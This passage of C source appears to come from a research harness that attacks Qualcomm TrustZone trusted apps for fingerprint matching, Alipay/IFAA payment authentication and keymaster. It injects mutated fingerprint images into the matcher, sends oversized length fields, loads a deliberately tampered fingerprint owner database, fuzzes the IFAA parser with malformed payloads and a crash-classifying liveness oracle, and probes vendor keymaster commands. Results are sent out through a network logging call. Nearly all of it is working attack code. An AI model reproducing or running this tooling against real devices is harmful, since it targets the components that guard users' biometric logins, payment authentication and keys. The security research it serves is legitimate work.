    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) { close(fdq.fd); close(ion); return; }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== seedimg start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr == 0 && h) {
        uint8_t *base = *(uint8_t **)h;
        if (base) {
            uint8_t img[0x2a00];
            uint32_t rs = (uint32_t)getpid() * 2654435761u + 0x9e3779b9u;
            int sent = 0;
            for (int v = 0; v < 120; v++) {
                int i, k;
                memcpy(img, seed, sizeof(img));
                rs ^= rs << 13; rs ^= rs >> 17; rs ^= rs << 5;
                k = (int)(rs % 10);
                switch (k) {
                case 0: { /* intensity gain */
                    int a = (int)(rs % 101) - 20;
                    for (i = 0; i < 0x2a00; i++) {
                        int val = seed[i] + a * ((int)seed[i] - 128) / 100;
                        img[i] = val < 0 ? 0 : val > 255 ? 255 : (uint8_t)val;
                    }
                    break;
                }
                case 1: { /* additive noise */
                    uint32_t n = rs | 1;
                    for (i = 0; i < 0x2a00; i++) {
                        n ^= n << 13; n ^= n >> 17; n ^= n << 5;
                        int val = seed[i] + (int)(n % 33) - 16;
                        img[i] = val < 0 ? 0 : val > 255 ? 255 : (uint8_t)val;
                    }
                    break;
                }
                case 2: { /* bit flips */
                    int cnt = 1 + (int)(rs % 64);
                    for (i = 0; i < cnt; i++) {
                        rs ^= rs << 13; rs ^= rs >> 17; rs ^= rs << 5;
                        img[rs % 0x2a00] ^= (uint8_t)(1u << (rs % 8));
                    }
                    break;
                }
                case 3: { /* wrap shift */
                    int dx = (int)(rs % 15) - 7, dy = (int)((rs >> 8) % 15) - 7;
                    uint8_t tmp[0x2a00];
                    for (i = 0; i < 0x2a00; i++) {
                        int x = (i % 56 - dx + 56) % 56;
                        int y = (i / 56 - dy + 192) % 192;
                        tmp[i] = seed[y * 56 + x];
                    }
                    memcpy(img, tmp, sizeof(img));
                    break;
                }
                case 4: { /* filled rectangle */
                    int x0 = (int)(rs % 56), y0 = (int)((rs >> 6) % 192);
                    int w = 1 + (int)((rs >> 12) % 20), hh = 1 + (int)((rs >> 17) % 40);
                    uint8_t fill = (rs >> 25) & 1 ? 0xff : (uint8_t)(rs >> 8);
                    int x, y;
                    for (y = y0; y < y0 + hh && y < 192; y++)
                        for (x = x0; x < x0 + w && x < 56; x++)
                            img[y * 56 + x] = fill;
                    break;
                }
                case 5: /* invert */
                    for (i = 0; i < 0x2a00; i++) img[i] = (uint8_t)(255 - seed[i]);
                    break;
                case 6: { /* threshold */
                    uint8_t t = (uint8_t)rs;
                    for (i = 0; i < 0x2a00; i++) img[i] = seed[i] > t ? 255 : 0;
                    break;
                }
                case 7: { /* truncate payload */
                    size_t off = rs % 0x2a00;
                    memset(img + off, 0, sizeof(img) - off);
                    break;
                }
                case 8: { /* swap rows */
                    int a = (int)(rs % 192), b = (int)((rs >> 8) % 192);
                    uint8_t tmp[56];
                    memcpy(tmp, img + a * 56, 56);
                    memcpy(img + a * 56, img + b * 56, 56);
                    memcpy(img + b * 56, tmp, 56);
                    break;
                }
                default: { /* random band */
                    int y0 = (int)(rs % 192), hh = 1 + (int)((rs >> 8) % 24);
                    uint32_t n = rs | 1;
                    int y, x;
                    for (y = y0; y < y0 + hh && y < 192; y++)
                        for (x = 0; x < 56; x++) {
                            n ^= n << 13; n ^= n >> 17; n ^= n << 5;
                            img[y * 56 + x] = (uint8_t)n;
                        }
                    break;
                }
                }
                int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, img, 0x2a00);
                uint32_t ist = ((uint32_t *)buf)[2];
                int useq = v & 1;  /* alternate identify / qualify_image */
                int rd = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, useq ? 4 : 3, 0, NULL, 0);
                uint32_t dst = ((uint32_t *)buf)[2];
                uint32_t d3 = ((uint32_t *)buf)[3];
                uint32_t d4 = ((uint32_t *)buf)[4];
                int was = send_alarmed;
                snprintf(ln, sizeof(ln),
                         "== seedimg v=%d k=%d op=%s inj=%d:%08x r=%d:%08x w3=%08x w4=%08x\n",
                         v, k, useq ? "q" : "id", ri, ist, rd, dst, d3, d4);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                sent++;
                if (ri < 0 || was) break;
            }
            snprintf(ln, sizeof(ln), "== seedimg done n=%d\n", sent);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
    }
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* Probe the declared-length trust: inject (6,4) with the real 0x2a00
 * payload but an overstated size field, then check liveness/identify.
 * Gated by --fpc-oversize. A TA crash here is a recoverable DoS. */
static void fpc_oversize_probe(FILE *o)
{
    char ln[256];
    static const uint32_t sizes[] = {
        0x2a00, 0x2a04, 0x2b00, 0x3000, 0x4000, 0x8000,
        0x10000, 0x100000, 0xffffffffu
    };
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) return;
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) { close(ion); return; }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) { close(ion); return; }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) { close(fdq.fd); close(ion); return; }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== oversize start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr == 0 && h) {
        uint8_t *base = *(uint8_t **)h;
        if (base) {
            uint8_t img[0x2a00];
            memset(img, 0x5a, sizeof(img));
            for (size_t i = 0; i < sizeof(sizes) / sizeof(sizes[0]); i++) {
                int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, sizes[i], img, 0x2a00);
                uint32_t ist = ((uint32_t *)buf)[2];
                int rd = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 3, 0, NULL, 0);
                uint32_t dst = ((uint32_t *)buf)[2];
                uint32_t d3 = ((uint32_t *)buf)[3];
                uint32_t d4 = ((uint32_t *)buf)[4];
                int was = send_alarmed;
                snprintf(ln, sizeof(ln),
                         "== oversize sz=%08x inj=%d:%08x id=%d:%08x w3=%08x w4=%08x\n",
                         sizes[i], ri, ist, rd, dst, d3, d4);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                if (ri < 0 || rd < 0 || was) break;
            }
        }
    }
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* fpctzapp fs group live test: dump the owner DB to scratch paths,
 * round-trip it, then load a tag-tampered copy. Also confirms the inject
 * size equality check. Never targets the active user.db. Gated by
 * --fpc-fsdb. */
static int fpc_fs_path_cmd(struct QSEECom_handle *h, uint8_t *base,
                           uint8_t *buf, int ionfd, uint32_t sub,
                           const char *path)
{
    uint32_t n = (uint32_t)strlen(path) + 1;
    return fpc_send_pkt(h, base, buf, ionfd, 2, sub, n,
                        (const uint8_t *)path, n);
}

static void fpc_fsdb_probe(FILE *o)
{
    char ln[256];
    char p1[160], p2[160], p3[160];
    mkdir("/data/local/tmp/fpdbprobe", 0777);
    snprintf(p1, sizeof(p1), "/data/local/tmp/fpdbprobe/own_%d.wrapped", getpid());
    snprintf(p2, sizeof(p2), "/persist/data/fpdbprobe_%d.wrapped", getpid());
    snprintf(p3, sizeof(p3), "/data/local/tmp/fpdbprobe/tamper_%d.wrapped", getpid());
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) return;
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) { close(ion); return; }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) { close(ion); return; }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) { close(fdq.fd); close(ion); return; }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== fsdb start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr == 0 && h) {
        uint8_t *base = *(uint8_t **)h;
        struct stat st;
        int r;
        if (!base) goto out;
#define FSDB_REOPEN() do { \
            QSEECom_shutdown_app(&h); h = NULL; \
            sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80); \
            base = (sr == 0 && h) ? *(uint8_t **)h : NULL; \
            snprintf(ln, sizeof(ln), "== fsdb reopen rc=%d base=%p\n", sr, (void *)base); \
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2); \
            if (!base) goto out; \
        } while (0)
        r = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 11, 0, NULL, 0);
        snprintf(ln, sizeof(ln), "== fsdb dbid0 rc=%d st=%08x id=%08x %08x\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)buf)[4], ((uint32_t *)buf)[5]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        r = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 8, 5, NULL, 0);
        snprintf(ln, sizeof(ln), "== fsdb count0 rc=%d st=%08x cnt=%08x id0=%08x\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)buf)[3], ((uint32_t *)buf)[4]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);

        r = fpc_fs_path_cmd(h, base, buf, fdq.fd, 0xd, p1);
        int e1 = errno;
        memset(&st, 0, sizeof(st)); stat(p1, &st);
        snprintf(ln, sizeof(ln), "== fsdb store_tmp rc=%d st=%08x rsp=%08x errno=%d size=%ld\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)(base + 0x40))[0], e1,
                 (long)st.st_size);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);

        r = fpc_fs_path_cmd(h, base, buf, fdq.fd, 0xd, p2);
        int e2 = errno;
        memset(&st, 0, sizeof(st)); stat(p2, &st);
        snprintf(ln, sizeof(ln), "== fsdb store_persist rc=%d st=%08x errno=%d size=%ld\n",
                 r, ((uint32_t *)buf)[2], e2, (long)st.st_size);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (st.st_size > 0) unlink(p2);

        FSDB_REOPEN();
        r = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 8, 5, NULL, 0);
        snprintf(ln, sizeof(ln), "== fsdb count1 rc=%d st=%08x cnt=%08x id0=%08x\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)buf)[3], ((uint32_t *)buf)[4]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);

        r = fpc_fs_path_cmd(h, base, buf, fdq.fd, 0xc, p1);
        int e3 = errno;
        snprintf(ln, sizeof(ln), "== fsdb load_own rc=%d st=%08x rsp=%08x errno=%d\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)(base + 0x40))[0], e3);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        r = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 8, 5, NULL, 0);
        snprintf(ln, sizeof(ln), "== fsdb count2 rc=%d st=%08x cnt=%08x id0=%08x\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)buf)[3], ((uint32_t *)buf)[4]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);

        FSDB_REOPEN();
        {
            int f = open(p1, O_RDONLY);
            int g = open(p3, O_WRONLY | O_CREAT | O_TRUNC, 0666);
            uint8_t tmp[0x1000];
            ssize_t n;
            int flipped = 0;
            if (f >= 0 && g >= 0) {
                snprintf(ln, sizeof(ln), "== fsdb tamper copy...\n");
                fprintf(o, "%s", ln);
                while ((n = read(f, tmp, sizeof(tmp))) > 0) {
                    if (!flipped && n > 0x30) { tmp[0x30] ^= 0x5a; flipped = 1; }
                    (void)!write(g, tmp, n);
                }
                fsync(g);
            }
            if (f >= 0) close(f);
            if (g >= 0) close(g);
            memset(&st, 0, sizeof(st)); stat(p1, &st);
            snprintf(ln, sizeof(ln), "== fsdb tamper flipped=%d size=%ld\n",
                     flipped, (long)st.st_size);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
        r = fpc_fs_path_cmd(h, base, buf, fdq.fd, 0xc, p3);
        int e4 = errno;
        snprintf(ln, sizeof(ln), "== fsdb load_tamper rc=%d st=%08x rsp=%08x errno=%d\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)(base + 0x40))[0], e4);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        r = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 11, 0, NULL, 0);
        snprintf(ln, sizeof(ln), "== fsdb dbid_after_tamper rc=%d st=%08x id=%08x %08x\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)buf)[4], ((uint32_t *)buf)[5]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);

        FSDB_REOPEN();
        r = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 8, 5, NULL, 0);
        snprintf(ln, sizeof(ln), "== fsdb count3 rc=%d st=%08x cnt=%08x id0=%08x\n",
                 r, ((uint32_t *)buf)[2], ((uint32_t *)buf)[3], ((uint32_t *)buf)[4]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);

        {
            uint8_t img[0x2a00];
            memset(img, 0x33, sizeof(img));
            r = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, img, 0x2a00);
            snprintf(ln, sizeof(ln), "== fsdb inject_eq rc=%d st=%08x\n",
                     r, ((uint32_t *)buf)[2]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            r = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a01, img, 0x2a00);
            snprintf(ln, sizeof(ln), "== fsdb inject_neq rc=%d st=%08x\n",
                     r, ((uint32_t *)buf)[2]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
        unlink(p1); unlink(p3);
#undef FSDB_REOPEN
    }
out:
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* Alipay/IFAA first contact: plain send_cmd with {u32 cmd, u32 sub}.
 * Only the safe branches identified statically (3/0, 9, 5/0) are sent.
 * Gated by --ifaa. */
static void ifaa_probe(FILE *o)
{
    char ln[512];
    static uint8_t sb[0x1000], rb[0x1000];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaa start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    for (uint32_t cmd = 3; cmd <= 9; cmd++) {
        /* Header: {u32 cmd, u32 total_len}; payload TLV at +8, len = total-8. */
        for (uint32_t total = 8; total <= 12; total += 4) {
            memset(sb, 0, sizeof(sb));
            memset(rb, 0, sizeof(rb));
            put32(sb, 0, cmd);
            put32(sb, 4, total);
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, sb, 0x40, rb, sizeof(rb));
            alarm(0);
            int n = 0;
            n += snprintf(ln + n, sizeof(ln) - n,
                          "== ifaa cmd=%u len=%u rc=%d errno=%d alarm=%d rb=",
                          cmd, total, rc, errno, send_alarmed);
            for (int w = 0; w < 24 && n < (int)sizeof(ln) - 12; w++)
                n += snprintf(ln + n, sizeof(ln) - n, "%08x",
                              *(uint32_t *)(rb + 4 * w));
            n += snprintf(ln + n, sizeof(ln) - n, "\n");
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (rc < 0 || send_alarmed) goto out;
        }
    }
out:
    QSEECom_shutdown_app(&h);
}

/* Alipay/IFAA oracle-guided payload fuzz: malformed {cmd,total_len,TLV}
 * payloads with a cmd8 liveness oracle after every trial. Status word
 * lives at rsp+sbuf_len (fixed 0x100). Gated by --ifaa-fuzz. */
static void ifaa_fuzz_probe(FILE *o)
{
    char ln[512];
    static uint8_t sb[0x200], rb[0x400];
    static const uint32_t lens[] = { 8, 9, 12, 16, 0x20, 0x40, 0x80, 0x100 };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaafz start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    uint32_t rs = (uint32_t)getpid() * 2654435761u + 0x9e3779b9u;
    for (int t = 0; t < 240; t++) {
        uint32_t cmd = 3 + (uint32_t)(t % 5);
        uint32_t total = lens[t % 8];
        memset(sb, 0, sizeof(sb));
        memset(rb, 0, sizeof(rb));
        put32(sb, 0, cmd);
        put32(sb, 4, total);
        if (total > 8) {
            int kind = t % 4;
            if (kind == 1) memset(sb + 8, 0xff, total - 8);
            else if (kind == 2) {
                put32(sb, 8, 1); put32(sb, 12, total - 12);
            } else if (kind == 3) {
                for (uint32_t i = 8; i < total; i++) {
                    rs ^= rs << 13; rs ^= rs >> 17; rs ^= rs << 5;
                    sb[i] = (uint8_t)rs;
                }
            }
            total = (total + 3) & ~3u;
        }
        uint32_t sl = total < 0x100 ? 0x100 : total;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, sl, rb, sizeof(rb));
        alarm(0);
        uint32_t st = *(uint32_t *)(rb + sl);
        snprintf(ln, sizeof(ln), "== ifaafz t=%d cmd=%u len=%u rc=%d alarm=%d st=%08x w4=%08x w8=%08x\n",
                 t, cmd, total, rc, send_alarmed, st,
                 *(uint32_t *)(rb + 4), *(uint32_t *)(rb + 8));
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (rc < 0 || send_alarmed) break;
        /* oracle: cmd8, fixed sbuf_len 0x100 */
        memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
        put32(sb, 0, 8); put32(sb, 4, 8);
        errno = 0; send_alarmed = 0; alarm(8);
        int orc = QSEECom_send_cmd(h, sb, 0x100, rb, sizeof(rb));
        alarm(0);
        int good = (orc == 0 && !send_alarmed &&
                    *(uint32_t *)(rb + 4) == 0x0c &&
                    *(uint32_t *)(rb + 8) == 0x58 &&
                    *(uint32_t *)(rb + 0x100) == 0);
        if (!good) {
            snprintf(ln, sizeof(ln), "== ifaafz ORACLE FAIL after t=%d orc=%d alarm=%d w4=%08x w8=%08x st=%08x\n",
                     t, orc, send_alarmed, *(uint32_t *)(rb + 4),
                     *(uint32_t *)(rb + 8), *(uint32_t *)(rb + 0x100));
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            break;
        }
    }
    QSEECom_shutdown_app(&h);
}

/* Keymaster vendor commands 0x200..0x206 from HLOS (non-destructive
 * first pass): zero request, short len, full response dump. Gated by
 * --km-probe. 0x207 (inline parser) and destructive IDs are excluded. */
static void km_probe_cmds(FILE *o)
{
    char ln[640];
    static uint8_t sb[0x400], rb[0x2000];
    static const uint32_t cmds[] = { 0x200, 0x201, 0x202, 0x203, 0x204, 0x205, 0x206 };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "keymaster", 0xA000);
    snprintf(ln, sizeof(ln), "== kmp start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    for (size_t i = 0; i < sizeof(cmds) / sizeof(cmds[0]); i++) {
        memset(sb, 0, sizeof(sb));
        memset(rb, 0, sizeof(rb));
        put32(sb, 0, cmds[i]);
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, sb, 0x40, rb, sizeof(rb));
        alarm(0);
        int n = 0;
        n += snprintf(ln + n, sizeof(ln) - n,
                      "== kmp cmd=%#06x rc=%d errno=%d alarm=%d w=", cmds[i], rc, errno, send_alarmed);
        for (int w = 0; w < 8 && n < (int)sizeof(ln) - 12; w++)
            n += snprintf(ln + n, sizeof(ln) - n, "%08x", *(uint32_t *)(rb + 4 * w));
        n += snprintf(ln + n, sizeof(ln) - n, "\n");
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (rc < 0 || send_alarmed) break;
    }
    QSEECom_shutdown_app(&h);
}

/* IFAA structured payload probe: request {cmd, total=24, skip=0,
 * L1=0, L2=0, TYPE=T} for cmd 3/5/6/7 and T 1..8, cmd8 oracle after
 * each. Gated by --ifaa-tlv. */
static void ifaa_tlv_probe(FILE *o)
{
    char ln[512];
    static uint8_t sb[0x200], rb[0x400];
    static const uint32_t cmds[] = { 3, 5, 6, 7 };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaatlv start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    for (size_t ci = 0; ci < sizeof(cmds) / sizeof(cmds[0]); ci++) {
        for (uint32_t T = 1; T <= 8; T++) {
            memset(sb, 0, sizeof(sb));
            memset(rb, 0, sizeof(rb));
            put32(sb, 0, cmds[ci]);
            put32(sb, 4, 24);
            put32(sb, 20, T);   /* payload+12: type after skip/L1/L2 */
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, sb, 0x100, rb, sizeof(rb));
            alarm(0);
            uint32_t st = *(uint32_t *)(rb + 0x100);
            int n = 0;
            n += snprintf(ln + n, sizeof(ln) - n,
                          "== ifaatlv cmd=%u T=%u rc=%d alarm=%d st=%08x w=",
                          cmds[ci], T, rc, send_alarmed, st);
            for (int w = 0; w < 8 && n < (int)sizeof(ln) - 12; w++)
                n += snprintf(ln + n, sizeof(ln) - n, "%08x", *(uint32_t *)(rb + 4 * w));
            n += snprintf(ln + n, sizeof(ln) - n, "\n");
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (rc < 0 || send_alarmed) goto out;
            /* cmd8 oracle */
            memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
            put32(sb, 0, 8); put32(sb, 4, 8);
            errno = 0; send_alarmed = 0; alarm(8);
            int orc = QSEECom_send_cmd(h, sb, 0x100, rb, sizeof(rb));
            alarm(0);
            if (orc != 0 || send_alarmed ||
                *(uint32_t *)(rb + 4) != 0x0c || *(uint32_t *)(rb + 8) != 0x58) {
                snprintf(ln, sizeof(ln), "== ifaatlv ORACLE FAIL after cmd=%u T=%u orc=%d\n",
                         cmds[ci], T, orc);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                goto out;
            }
        }
    }
out:
    QSEECom_shutdown_app(&h);
}

/* IFAA crash classifier: repeat the T=1 failure, then probe liveness
 * with cmd8 on the same handle and classify the trigger. --ifaa-crash */
static int ifaa_oracle_h(struct QSEECom_handle *h, FILE *o, const char *tag)
{
    char ln[256];
    static uint8_t sb[0x200], rb[0x400];
    memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
    put32(sb, 0, 8); put32(sb, 4, 8);
    errno = 0; send_alarmed = 0; alarm(8);
    int rc = QSEECom_send_cmd(h, sb, 0x100, rb, sizeof(rb));
    alarm(0);
    int good = (rc == 0 && !send_alarmed &&
                *(uint32_t *)(rb + 4) == 0x0c && *(uint32_t *)(rb + 8) == 0x58);
    snprintf(ln, sizeof(ln), "== ifaacr oracle %s rc=%d alarm=%d good=%d w4=%08x w8=%08x\n",
             tag, rc, send_alarmed, good, *(uint32_t *)(rb + 4), *(uint32_t *)(rb + 8));
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    return good;
}

static void ifaa_crash_send(struct QSEECom_handle *h, FILE *o, const char *tag,
                            uint32_t cmd, uint32_t total, uint32_t T, uint32_t sl)
{
    char ln[320];
    static uint8_t sb[0x200], rb[0x400];
    memset(sb, 0, sizeof(sb)); memset(rb, 0, sizeof(rb));
    put32(sb, 0, cmd); put32(sb, 4, total); put32(sb, 20, T);
    errno = 0; send_alarmed = 0; alarm(8);
    int rc = QSEECom_send_cmd(h, sb, sl, rb, sizeof(rb));
    alarm(0);
    uint32_t st = *(uint32_t *)(rb + sl);
    snprintf(ln, sizeof(ln), "== ifaacr send %s cmd=%u total=%u T=%u sl=%#x rc=%d alarm=%d st=%08x w4=%08x w8=%08x\n",
             tag, cmd, total, T, sl, rc, send_alarmed, st,
             *(uint32_t *)(rb + 4), *(uint32_t *)(rb + 8));
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
}

static void ifaa_crash_probe(FILE *o)
{
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaacr start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    snprintf(ln, sizeof(ln), "== ifaacr handle base=%p sb_len=%u\n",
             *(void **)h, *(uint32_t *)((char *)h + 8));
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    /* 1. control oracle before any structured request */
    ifaa_oracle_h(h, o, "baseline-100");
    /* 2. does T1 with a short-but-sufficient buffer break the state? */
    ifaa_crash_send(h, o, "T1/40", 3, 24, 1, 0x40);
    ifaa_oracle_h(h, o, "after-T1-40");
    /* 3. the 0x100 variant */
    ifaa_crash_send(h, o, "T1/100", 3, 24, 1, 0x100);
    ifaa_oracle_h(h, o, "after-T1-100");
    /* 4. fresh handle: per-client or global state? */
    QSEECom_shutdown_app(&h);
    h = NULL;
    sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaacr restart rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    ifaa_oracle_h(h, o, "fresh-handle-100");
    /* 5. declared total_len larger than the copied sbuf_len */
    ifaa_crash_send(h, o, "T1/sl14", 3, 24, 1, 0x14);
    ifaa_oracle_h(h, o, "after-T1-sl14");
    ifaa_crash_send(h, o, "T1/sl10", 3, 24, 1, 0x10);
    ifaa_oracle_h(h, o, "after-T1-sl10");
    /* 6. control with a valid short length */
    ifaa_crash_send(h, o, "ctrl-total8/40", 3, 8, 0, 0x40);
    ifaa_oracle_h(h, o, "after-ctrl");
    QSEECom_shutdown_app(&h);
}

/* IFAA parser response dump: send {3,total=24,0,0,0,T} for T=0..8 and
 * sl=0x40/0x100, dump the parser output object at rb+sl+4. --ifaa-resp */
static void ifaa_resp_probe(FILE *o)
{
    char ln[512];
    static uint8_t sb[0x200], rb[0x400];
    static const uint32_t sls[] = { 0x40, 0x100 };
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "alipay", 0x1000);
    snprintf(ln, sizeof(ln), "== ifaar start rc=%d h=%p sb_len=%u errno=%d\n",
             sr, (void *)h, h ? *(uint32_t *)((char *)h + 8) : 0, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    if (!ifaa_oracle_h(h, o, "baseline")) goto out;
    for (size_t si = 0; si < sizeof(sls) / sizeof(sls[0]); si++) {
        for (uint32_t T = 0; T <= 8; T++) {
            memset(sb, 0, sizeof(sb));
            memset(rb, 0, sizeof(rb));
            put32(sb, 0, 3);
            put32(sb, 4, 24);
            put32(sb, 20, T);
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, sb, sls[si], rb, sizeof(rb));
            alarm(0);
            uint32_t st = *(uint32_t *)(rb + sls[si]);
            int n = 0;
            n += snprintf(ln + n, sizeof(ln) - n,
                          "== ifaar sl=%#x T=%u rc=%d alarm=%d st=%08x obj=",
                          sls[si], T, rc, send_alarmed, st);
            for (int w = 0; w < 12 && n < (int)sizeof(ln) - 12; w++)
                n += snprintf(ln + n, sizeof(ln) - n, "%08x",
                              *(uint32_t *)(rb + sls[si] + 4 + 4 * w));
            n += snprintf(ln + n, sizeof(ln) - n, "\n");
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (rc < 0 || send_alarmed) goto out;
            if (!ifaa_oracle_h(h, o, "after")) goto out;
        }
    }
out:
    QSEECom_shutdown_app(&h);
}

/* IFAA T=1 input-dependence probe: vary skip/L1/L2 and buffer fill,
 * dump the 0x30-byte output object. Gated by --ifaa-in. */
static void ifaa_in_probe(FILE *o)
{
    char ln[512];
    static uint8_t sb[0x800], rb[0x400];
    struct {
